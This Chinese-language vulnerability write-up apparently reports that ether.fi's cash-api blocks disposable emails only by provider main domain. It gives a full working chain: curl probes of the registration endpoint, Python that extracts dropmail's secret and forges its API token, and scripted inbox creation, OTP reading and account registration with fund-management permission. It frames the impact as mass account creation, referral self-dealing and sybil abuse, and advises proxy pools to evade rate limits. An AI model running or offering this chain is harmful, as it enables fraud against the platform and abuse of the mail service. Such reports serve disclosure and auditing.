# ether.fi cash-api：一次性邮箱「供应商黑名单」被兄弟域绕过 → 匿名批量建号

## 结论（判据）
`/api/v2/auth/send-email-otp/register-new` 对一次性邮箱做的是**供应商主域黑名单**，
同一供应商的其它域未收录即放行：

| 结果 | HTTP/错误码 | 域名示例 |
|---|---|---|
| 放行 | 1248（后续发码 201） | pickmail.org, mailpwr.com, mailtowin.com, maximail.vip, mimimail.me, pickmemail.com, 10mail.info |
| 拦截 | 1264 | dropmail.me, emlhub.com, 10mail.org 等 10 个 |

黑名单只覆盖了 dropmail 服务的一个子集（dropmail.me 主域 + eml* / 10mail.org 等），
同服务的兄弟域全部漏网。用兄弟域即可匿名完成注册全链，并自动获得：
Turnkey 子组织、Optimism 上的 userSafe、referralCode、`canManageFunds` 权限位。
危害面 = 无限批量建号 / 推荐返现自撸 / 活动 sybil。

## 前置条件
- 可匿名访问目标 `https://<cash-api-host>/api/v2/auth/*`
- 可访问 `https://dropmail.me/api/graphql`（免费、无 captcha、无需注册）
- 目标放行域名单中存在未收录的同供应商域

## 复现步骤

### 0. 域名放行对照（先做，别猜）
对每个候选域发一发，看错误码（1248 放行 / 1264 拦截）：

```bash
curl -s -o /dev/null -w '%{http_code}\n' -X POST \
  'https://<cash-api-host>/api/v2/auth/send-email-otp/register-new' \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe@pickmail.org"}'
```

放行域返回 `HTTP 201 Created`（Content-Length: 0），并带限流头
`x-ratelimit-limit: 10`、`x-ratelimit-reset: 120`。

### 1. 取 dropmail GraphQL token（无需 captcha）
dropmail 前端页面里有 `meta data-k`，值反转后 base64 解码得到 graphql secret
（观察值为 `tm_graphql_secret_2026`）。token 形如：

```
website_<YYYYMMDD><16位随机>_<FNV32(randomPart + secret) 的 hex>
```

参考实现：

```python
import base64, datetime, random, string, requests

r = requests.get("https://dropmail.me/")
meta = re.search(r'data-k="([^"]+)"', r.text).group(1)
secret = base64.b64decode(meta[::-1]).decode()      # 反转再解码

rnd = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))
h = 0x811c9dc5
for ch in (rnd + secret).encode():
    h = ((h ^ ch) * 0x01000193) & 0xffffffff
token = "website_%s%s_%08x" % (datetime.date.today().strftime("%Y%m%d"), rnd, h)
```

### 2. 在放行域上建收件箱
domainId 为 `base64("Domain:<id>")`：`RG9tYWluOjIw` = mailpwr.com，`RG9tYWluOjg5` = pickmail.org。

```bash
curl -s -X POST "https://dropmail.me/api/graphql/$TOKEN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'query=mutation { introduceSession(input:{withAddress:true, domainId:"RG9tYWluOjIw"}){ id addresses{ address restoreKey } expiresAt } }'
# => {"data":{"introduceSession":{"id":"U2Vz...","addresses":[{"address":"08hn6wc860@mailpwr.com",...}]}}}
```

### 3. 发码
```bash
curl -s -i -X POST 'https://<cash-api-host>/api/v2/auth/send-email-otp/register-new' \
  -H 'Content-Type: application/json' \
  -d '{"email":"08hn6wc860@mailpwr.com"}'
# HTTP/1.1 201 Created   (Content-Length: 0)
```

### 4. 读信取 OTP（全程序化，无需人工）
```bash
curl -s -X POST "https://dropmail.me/api/graphql/$TOKEN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'query=query { session(id:"<introduceSession.id>"){ id mails{ id receivedAt toAddr fromAddr headerSubject text } } }'
```

回包里 `headerSubject: "Email confirmation Code"`、`text: "Your verification code is: <6位数字>"`，
发件人为 `bounce+...@mg.<domain>`（Mailgun）。

### 5. 注册拿会话
```bash
curl -s -i -X POST 'https://<cash-api-host>/api/v2/auth/register/personal' \
  -H 'Content-Type: application/json' \
  -d '{"email":"08hn6wc860@mailpwr.com","code":"<6位OTP>","termsAccepted":true,"marketingAccepted":false}'
```

判据：`HTTP/1.1 201` + `Set-Cookie: session_<uuid>=<uuid>; Max-Age=7776000; Path=/; HttpOnly; Secure; SameSite=Lax`
（实测会话值 `<REDACTED>`）。body 含 `isEmailVerified:true`、`referralCode`、
`personalAccounts[0].turnkeyAddress`、`personalAccounts[0].safe.userSafeAddress` 与 `chainId`。

### 6. 会话可用性回读（确认不是半成品号）
```bash
curl -s 'https://<cash-api-host>/api/v2/users/me' \
  -H 'Cookie: session_<uuid>=<uuid>' \
  -H 'X-Active-User: <uuid>'
```

实测 `HTTP 200 / 3478 字节`，`permissions` 含 `canManageFunds`，`creditCards: []`、`rainReady: false`。

再读该号自己的额度（同一会话，验证权限位真实生效）：

```bash
curl -s 'https://<cash-api-host>/api/v2/account-safe/<safeId>/spending-limits' \
  -H 'Cookie: session_<uuid>=<uuid>'
# => 200 {"data":{"daily":{"limit":100000,"used":0},"monthly":{"limit":1000000,"used":0}}}
```

## 判据 / 失败时的常见原因
- **1248 vs 1264 才是判据**，不要只看 HTTP 200/201。
- 1264：该域已被加入黑名单，换同供应商其它域再试（先对照探测，一次可批量筛）。
- 放行但收不到信：Mailgun 投递延迟，轮询 session 查询 30–60s；或域被上游临时拒信。
- `x-ratelimit-*`：发码按出口 IP 限流，10 次 / 120s，批量注册必须代理池。
- domainId 失效：dropmail 侧域名表会变，重新从页面/接口取域列表，base64 编码成 `Domain:<id>`。
- 若注册流程新增图形验证码/captcha，则本条链失效，转其它注册面。

## 通用教训（可迁移）
按「邮箱供应商」做黑名单时，只封主域会漏掉同供应商的兄弟域。
审计任何 disposable-email 黑名单：抓齐该服务对外公布的全部可注册域，
逐一探测放行/封禁，兄弟域通常是最短绕过路径。

## 脱敏说明
会话 UUID、OTP 与钱包/Safe 地址均为测试账号数据，正文已用占位符或 `<REDACTED>` 替代，
复现时按流程现场生成即可。